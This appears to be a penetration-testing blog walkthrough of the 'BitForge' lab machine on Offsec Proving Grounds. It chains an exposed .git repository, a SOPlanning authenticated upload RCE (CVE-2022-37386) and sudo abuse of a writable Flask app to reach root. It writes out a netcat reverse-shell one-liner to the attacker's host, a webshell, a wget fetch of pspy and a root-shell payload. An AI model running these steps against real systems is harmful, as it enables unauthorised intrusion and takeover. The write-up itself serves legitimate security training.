---
layout: post
title: "Offsec Proving Grounds - Bitforge Walkthrough"
subtitle: "Intermediate Difficulty"
date: 2026-06-14
author: "May Azcarraga"
categories: [security, penetration-testing]
tags: [offsec, proving-grounds, linux]
img: ":2026-06-14-bitforge/Pasted-image-20260614111540.png"
image_viewer_on: true
image_lazy_loader_on: true
---

# BitForge — Proving Grounds

**IP:** 192.168.210.186  
**OS:** Linux  
**Stack:** Apache, PHP, MySQL 8.0.40, SOPlanning v1.52.01, Flask  
**Vulnerability chain:** `.git` exposure → git history forensics → MySQL creds → SOPlanning RCE → pspy64 cron leak → Flask `app.py` write → root

---

## Overview

BitForge is one of those boxes where the first foothold feels like it shouldn't work — who exposes their `.git` directory in production? But it happens, and when it does, the full commit history is reconstructable, including files that were deleted specifically because they had credentials in them. From there it's a chain: the credentials open a database, the database lets you manipulate a web app's password hash, and the web app has a known RCE. The escalation to root has a similar feel — a cron job leaks a password in plaintext, and the sudo entry is just close enough to writable to abuse.

---

## Reconnaissance

### 2.1 Port Scan

```bash
nmap -Pn -p- -sV -sC -A 192.168.210.186
```

**Open ports:**

| Port | Service | Version |
|------|---------|---------|
| 22/tcp | SSH | OpenSSH 9.6p1 Ubuntu |
| 80/tcp | HTTP | Apache httpd |
| 3306/tcp | MySQL | MySQL 8.0.40 |

Port 80 immediately redirected to `bitforge.lab`:

```bash
echo "192.168.210.186  bitforge.lab" >> /etc/hosts
```

### 2.2 Service / Web Enumeration

Browsing to `bitforge.lab`, I found a marketing landing page for a fictional software company. The top navigation bar contained an **Employee Planning Portal** link that redirected to `http://plan.bitforge.lab/www/index.php`. I added the subdomain to `/etc/hosts` and visited it:

```bash
echo "192.168.210.186  plan.bitforge.lab" >> /etc/hosts
```

![:img](:2026-06-14-bitforge/Pasted-image-20260614111703.png)

![:img](:2026-06-14-bitforge/Pasted-image-20260614111832.png)

The application footer identified it as **Simple Online Planning v1.52.01** — a project planning web application with a known authenticated RCE vulnerability (CVE-2022-37386 / EDB-52082). The SOPlanning source is publicly available:

> SOPlanning v1.52.01 source: https://master.dl.sourceforge.net/project/soplanning/soplanning/1.52.01/soplanning.zip?viasf=1

I ran feroxbuster against the bare IP `http://192.168.210.186` — the `.git` directory was served on the IP, not the virtualhost:

```bash
feroxbuster -u http://192.168.210.186 -C 403 404 405 503 -x php,txt,html -t 10 -r -q
```

**Key findings:**

```
200  http://192.168.210.186/.git/HEAD
200  http://192.168.210.186/.git/config
200  http://192.168.210.186/.git/index
200  http://192.168.210.186/.git/logs/HEAD
```

![:img](:2026-06-14-bitforge/Pasted-image-20260614111540.png)

An accessible `.git` directory allows an attacker to reconstruct the full repository history, including files that were deleted or never deployed to the webroot. This is especially dangerous when developers use the repository to track configuration files containing credentials — a `git show` on any prior commit will restore whatever was removed.

---

## Vulnerability Identification

Two attack surfaces identified:

1. **Exposed `.git` directory on port 80** — the full repository history is reconstructable via `git-dumper`, including any credentials committed and later deleted.
2. **SOPlanning v1.52.01 at `plan.bitforge.lab`** — CVE-2022-37386 / EDB-52082 is an authenticated file upload RCE. Authentication is required, making the `.git` credential leak the prerequisite for exploitation.

![:img](:2026-06-14-bitforge/Pasted-image-20260614114531.png)

![:img](:2026-06-14-bitforge/Pasted-image-20260614114613.png)

---

## Exploitation

### Step 1: Git History Forensics — Credential Recovery

I used `git-dumper` to reconstruct the repository from the exposed `.git` endpoint. Unlike a simple `wget`, git-dumper traverses the full object graph and restores the working tree:

> Tool: https://github.com/arthaud/git-dumper

```bash
git-dumper http://192.168.210.186/.git ./bitforge-git
cd bitforge-git
git log --oneline
```

```
1ce700a (HEAD -> main) created .env to store the database configuration
eaf6c81 removing db-config due to hard coded credentials
18833b8 added the database configuration
f4f6de6 setting up login and index page for the BitForge website
```

![:img](:2026-06-14-bitforge/Pasted-image-20260614114359.png)

The commit message **"removing db-config due to hard coded credentials"** on `eaf6c81` indicated credentials existed in the prior commit. I recovered the deleted file:

```bash
git show 18833b811e967ab8bec631344a6809aa4af59480
```

```diff
diff --git a/db-config.php b/db-config.php
new file mode 100644
--- /dev/null
+++ b/db-config.php
@@ -0,0 +1,19 @@
+<?php
+$dbHost = 'localhost';
+$dbName = 'bitforge_customer_db';
+$username = 'BitForgeAdmin';
+$password = 'B1tForG3S0ftw4r3S0lutions';
```

![:img](:2026-06-14-bitforge/Pasted-image-20260614113015.png)

| Username | Password |
|----------|----------|
| `BitForgeAdmin` | `B1tForG3S0ftw4r3S0lutions` |

### Step 2: MySQL Access — SOPlanning Password Hash Replacement

With MySQL credentials recovered, my immediate goal was to locate SOPlanning's user table and replace the admin password hash to satisfy the exploit's authentication requirement.

> **Note:** Autorecon can trigger MySQL's connection error threshold, blocking the Kali host. Connect immediately after any machine revert before running scanners.

```bash
mysql -u BitForgeAdmin -h 192.168.210.186 -P 3306 -p'B1tForG3S0ftw4r3S0lutions' --skip-ssl
```

> `--skip-ssl` prevents the MariaDB client from initiating a TLS handshake. Pass the password inline with no space after `-p`.

```sql
use soplanning;
select user_id, login, password from planning_user;
```

```
+-----------+-------+------------------------------------------+
| user_id   | login | password                                 |
+-----------+-------+------------------------------------------+
| ADM       | admin | 77ba9273d4bcfa9387ae8652377f4c189e5a47ee |
+-----------+-------+------------------------------------------+
```

![:img](:2026-06-14-bitforge/Pasted-image-20260614120305.png)

The 40-character hex value identified it as a SHA1 hash. Cracking with `hashcat -m 100` against rockyou.txt returned no match. Generating a plain `SHA1('admin')` and inserting it also failed at login.

![:img](:2026-06-14-bitforge/Pasted-image-20260614120521.png)

Reviewing `soplanning/includes/class_user.inc` from the publicly available source explained why — SOPlanning prepends and appends a non-standard byte sequence (Unicode U+00B0, `\xc2\xb0` in UTF-8) to the password before hashing:

```php
public function hashPassword($password) {
    return sha1("°" . $password . "°");
}
```

This means any externally generated hash will not match what SOPlanning expects. The reliable approach is to use the known default hash from `soplanning/includes/demo_data.inc`, inserted during application setup for `admin:admin`:

> Reference: https://github.com/Worteks/soplanning/blob/master/includes/demo_data.inc

```sql
UPDATE planning_user SET password='df5b909019c9b1659e86e0d6bf8da81d6fa3499e' WHERE user_id='ADM';
```

![:img](:2026-06-14-bitforge/Pasted-image-20260614115611.png)

![:img](:2026-06-14-bitforge/Pasted-image-20260614120800.png)

![:img](:2026-06-14-bitforge/Pasted-image-20260614120821.png)

### Step 3: SOPlanning RCE — Reverse Shell (CVE-2022-37386 / EDB-52082)

> Exploit reference: https://www.exploit-db.com/exploits/52082

```bash
python 52082.py -t 'http://plan.bitforge.lab/www' -u admin -p admin
```

```
[+] Uploaded ===> File '0y3.php' was added to the task !
[+] Exploit completed.
Access webshell here: http://plan.bitforge.lab/www/upload/files/bri4q1/0y3.php?cmd=<command>
Do you want an interactive shell? (yes/no) yes
soplaning:~$
```

The exploit abuses an authenticated file upload vulnerability to plant a PHP webshell under the application's upload directory. The webshell accepts arbitrary commands via the `cmd` parameter.

The box has outbound egress filtering — ports 22 and 1337 did not connect back. Port 80 succeeded:

```bash
# Kali listener
nc -lvnp 80

# reverse shell via exploit prompt
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/bash -i 2>&1|nc 192.168.45.186 80 >/tmp/f
```

Shell received and stabilised:

```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'
# Ctrl+Z
stty raw -echo; fg
export TERM=xterm
```

```
www-data@BitForge:/$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

![:img](:2026-06-14-bitforge/Pasted-image-20260614121253.png)

---

## Post-Exploitation / Local Enumeration

```bash
id && uname -a
sudo -l
find / -perm -4000 -type f 2>/dev/null
cat /etc/crontab
ls -la /etc/cron*
```

Checking `sudo -l` as `www-data` returned no entries. SUID binaries and writable cron directories yielded no viable paths. I captured the local flag and proceeded to process monitoring:

```
www-data@BitForge:/$ find / -name local.txt 2>/dev/null
/home/jack/local.txt
www-data@BitForge:/$ cat /home/jack/local.txt
59fc2880819b49bc2038eb978677583b
```

**Interesting findings:**
- User `jack` exists on the system (`/etc/passwd`)
- No direct sudo access as `www-data`
- No obvious SUID or cron paths — escalated to pspy64 for process monitoring

![:img](:2026-06-14-bitforge/Pasted-image-20260614122253.png)

![:img](:2026-06-14-bitforge/Pasted-image-20260614122441.png)

![:img](:2026-06-14-bitforge/Pasted-image-20260614122547.png)

---

## Privilege Escalation

### 6.1 Lateral Movement to jack — pspy64 Cron Credential Leak

pspy64 monitors running processes without requiring root privileges by reading from `/proc`. The `-p` flag captures full process argument strings — critical for catching credentials passed on the command line — and `-i 1000` sets the poll interval to 1000ms.

> Tool: https://github.com/DominicBreuker/pspy

```bash
# Kali
python3 -m http.server 8080
```

```bash
# Target
cd /tmp
wget http://192.168.45.186:8080/pspy64
chmod +x pspy64
timeout 60 ./pspy64 -p -i 1000
```

![:img](:2026-06-14-bitforge/Pasted-image-20260614122341.png)

Within a minute a root-owned cron job appeared, passing jack's password directly on the command line in plaintext:

```
2026/06/14 19:50:01 CMD: UID=0  PID=53286  | mysqldump -u jack -pj4cKF0rg3@445 soplanning
```

| Username | Password |
|----------|----------|
| `jack` | `j4cKF0rg3@445` |

```bash
ssh jack@192.168.210.186
# password: j4cKF0rg3@445
```

![:img](:2026-06-14-bitforge/Pasted-image-20260614125302.png)

### 6.2 Root — Writable Flask Entrypoint via sudo

```bash
sudo -l
```

```
User jack may run the following commands on bitforge:
    (root) NOPASSWD: /usr/bin/flask_password_changer
```

![:img](:2026-06-14-bitforge/Pasted-image-20260614130201.png)

I checked the file type before investigating further:

```bash
file /usr/bin/flask_password_changer
# /usr/bin/flask_password_changer: Bourne-Again shell script, ASCII text executable

cat /usr/bin/flask_password_changer
```

```bash
#!/bin/bash
cd /opt/password_change_app
/usr/local/bin/flask run --host 127.0.0.1 --port 9000 --no-debug
```

```bash
ls -la /opt/password_change_app
```

```
drwxr-xr-x 4 jack jack 4096 Jan 16 2025 .
drwxr-xr-x 4 root root 4096 Jan 16 2025 ..
-rw-r--r-- 1 jack jack  134 Jan 16 2025 app.py
drwxrwxr-x 2 jack jack 4096 Jan 16 2025 __pycache__
drwxr-xr-x 2 jack jack 4096 Jan 16 2025 templates
```

Jack owns `app.py`. Flask's startup process imports `app.py` as a Python module — all top-level statements execute immediately in the context of the running process. Since the script runs as root via sudo, any top-level code in `app.py` executes as root before Flask initialises.

![:img](:2026-06-14-bitforge/Pasted-image-20260614130017.png)

I overwrote `app.py` with a payload that spawns a shell at import time. The `-p` flag on bash preserves the effective UID, preventing privilege drop:

```python
import os
os.system('/usr/bin/bash -p')

from flask import Flask, render_template
app = Flask(__name__)

@app.route("/")
def home():
    return render_template("index.html")
```

```bash
sudo /usr/bin/flask_password_changer
```

```
root@BitForge:/opt/password_change_app# id
uid=0(root) gid=0(root) groups=0(root)
```

![:img](:2026-06-14-bitforge/Pasted-image-20260614132108.png)

---

## Proof

```bash
hostname && whoami && cat /root/proof.txt && ip a
```

```
BitForge
root
805a2f38e2ca1319421a0751370637ba
1: lo: <LOOPBACK,UP,LOWER_UP> mtu 65536 qdisc noqueue state UNKNOWN
    inet 127.0.0.1/8 scope host lo
3: ens192: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc mq state UP
    inet 192.168.210.186/24 brd 192.168.210.255 scope global ens192
```

![:img](:2026-06-14-bitforge/Pasted-image-20260614130342.png)

---

## What I Learned

**What worked:** Scanning the bare IP before the virtualhost. The `.git` directory was not accessible from `bitforge.lab` but was exposed on `192.168.210.186` directly. Virtualhost-specific content can hide attack surfaces — always check the IP as well.

**What I got stuck on:** The SOPlanning SHA1 hash was wrapped in a non-ASCII byte (Unicode U+00B0) — standard hashcat attempts returned nothing. Generating a plain `SHA1('admin')` also failed. Reading the application source to find the custom `hashPassword()` function was necessary before the hash made sense, and using the `demo_data.inc` known-good hash was the clean solution.

**Key takeaway:** When a hash doesn't crack, read the application source. Custom hashing schemes are often undocumented but visible in open-source code. Application-seeded demo hashes (from install scripts or demo data files) are a reliable shortcut when the password is a known default like `admin:admin`.

---

## References

- CVE-2022-37386 — SOPlanning Authenticated RCE
- EDB-52082 — https://www.exploit-db.com/exploits/52082
- SOPlanning v1.52.01 source — https://master.dl.sourceforge.net/project/soplanning/soplanning/1.52.01/soplanning.zip?viasf=1
- SOPlanning demo_data.inc (default hash source) — https://github.com/Worteks/soplanning/blob/master/includes/demo_data.inc
- git-dumper — https://github.com/arthaud/git-dumper
- pspy — https://github.com/DominicBreuker/pspy
- CWE-540: Inclusion of Sensitive Information in Source Code
